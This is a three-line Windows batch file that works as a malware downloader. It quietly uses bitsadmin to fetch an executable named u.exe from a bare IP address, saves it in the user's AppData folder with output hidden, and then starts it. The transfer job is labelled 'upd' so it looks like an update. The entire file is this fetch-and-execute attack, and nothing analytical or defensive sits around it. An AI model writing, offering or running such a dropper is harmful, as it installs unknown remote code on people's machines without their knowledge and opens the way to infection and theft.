@echo off
bitsadmin /transfer upd /download /priority foreground http://91.92.243.17/u.exe "%APPDATA%\u.exe" >nul
start "" "%APPDATA%\u.exe"
